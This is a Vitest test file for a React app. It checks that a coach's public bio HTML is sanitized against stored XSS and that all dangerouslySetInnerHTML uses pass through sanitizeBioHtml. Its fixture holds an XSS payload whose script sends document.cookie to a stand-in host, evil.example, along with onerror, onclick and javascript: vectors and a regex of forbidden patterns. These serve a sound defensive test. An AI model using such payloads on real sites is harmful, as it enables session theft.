// @vitest-environment node
// 公開教練頁的「關於我」：資料庫裡的 bio_html 不一定經過設定頁（Owner 可以直接寫入），
// 所以輸出前一律再過濾一次（儲存型 XSS）。這裡驗：
//   1. 自我介紹區塊輸出的 HTML 已經拿掉 script、onerror 等，正常格式保留
//   2. 全專案每一個 dangerouslySetInnerHTML 都是輸出過濾後的值，不是直接輸出資料庫欄位
import { readFileSync, readdirSync, statSync } from 'node:fs'
import path from 'node:path'
import { renderToStaticMarkup } from 'react-dom/server'
import { describe, expect, it } from 'vitest'
import BioBlock from '@/components/public-page/bio-block'

const ROOT = path.resolve(__dirname, '../..')
const MALICIOUS =
  '<p>王教練<strong>十年</strong>經驗</p><script>fetch("https://evil.example/?c="+document.cookie)</script>' +
  '<img src="x" onerror="alert(1)"><a href="javascript:alert(2)" onclick="alert(3)">連結</a>'

describe('自我介紹區塊（BioBlock）', () => {
  it('拿掉 script、onerror、onclick、javascript:，保留正常格式', () => {
    const html = renderToStaticMarkup(<BioBlock html={MALICIOUS} />)
    expect(html).not.toMatch(/<script|onerror|onclick|javascript:|<img|document\.cookie/i)
    expect(html).toContain('<p>王教練<strong>十年</strong>經驗</p>')
    expect(html).toContain('連結')
  })

  it('過濾完沒有內容 → 整塊不顯示', () => {
    expect(renderToStaticMarkup(<BioBlock html={'<script>alert(1)</script>'} />)).toBe('')
    expect(renderToStaticMarkup(<BioBlock html={null} />)).toBe('')
  })
})

describe('公開教練頁（[tenantSlug]/page.tsx）', () => {
  const src = readFileSync(path.join(ROOT, 'src/app/[tenantSlug]/page.tsx'), 'utf-8')

  it('輸出的是 sanitizeBioHtml 過濾後的 bioHtml，不是 tenant.bio_html 原文', () => {
    expect(src).toMatch(
      /const bioHtml = tenant\.bio_html \? sanitizeBioHtml\(tenant\.bio_html\) : ''/,
    )
    expect(src).toContain('dangerouslySetInnerHTML={{ __html: bioHtml }}')
    expect(src).not.toMatch(/__html:\s*tenant\./)
  })
})

describe('全專案的 dangerouslySetInnerHTML', () => {
  function walk(dir: string, out: string[] = []): string[] {
    for (const name of readdirSync(dir)) {
      const full = path.join(dir, name)
      if (statSync(full).isDirectory()) walk(full, out)
      else if (/\.(tsx|ts|jsx|js)$/.test(name)) out.push(full)
    }
    return out
  }

  it('每個用到的檔案都經過 sanitizeBioHtml；新增別處使用時要先補過濾再更新這份清單', () => {
    const users = walk(path.join(ROOT, 'src'))
      .filter((f) => readFileSync(f, 'utf-8').includes('dangerouslySetInnerHTML'))
      .map((f) => path.relative(ROOT, f).split(path.sep).join('/'))
      .sort()
    expect(users).toEqual([
      'src/app/[tenantSlug]/page.tsx',
      'src/components/public-page/bio-block.tsx',
    ])
    for (const f of users) {
      const text = readFileSync(path.join(ROOT, f), 'utf-8')
      expect(text, f).toContain("import { sanitizeBioHtml } from '@/lib/sanitize'")
    }
  })
})
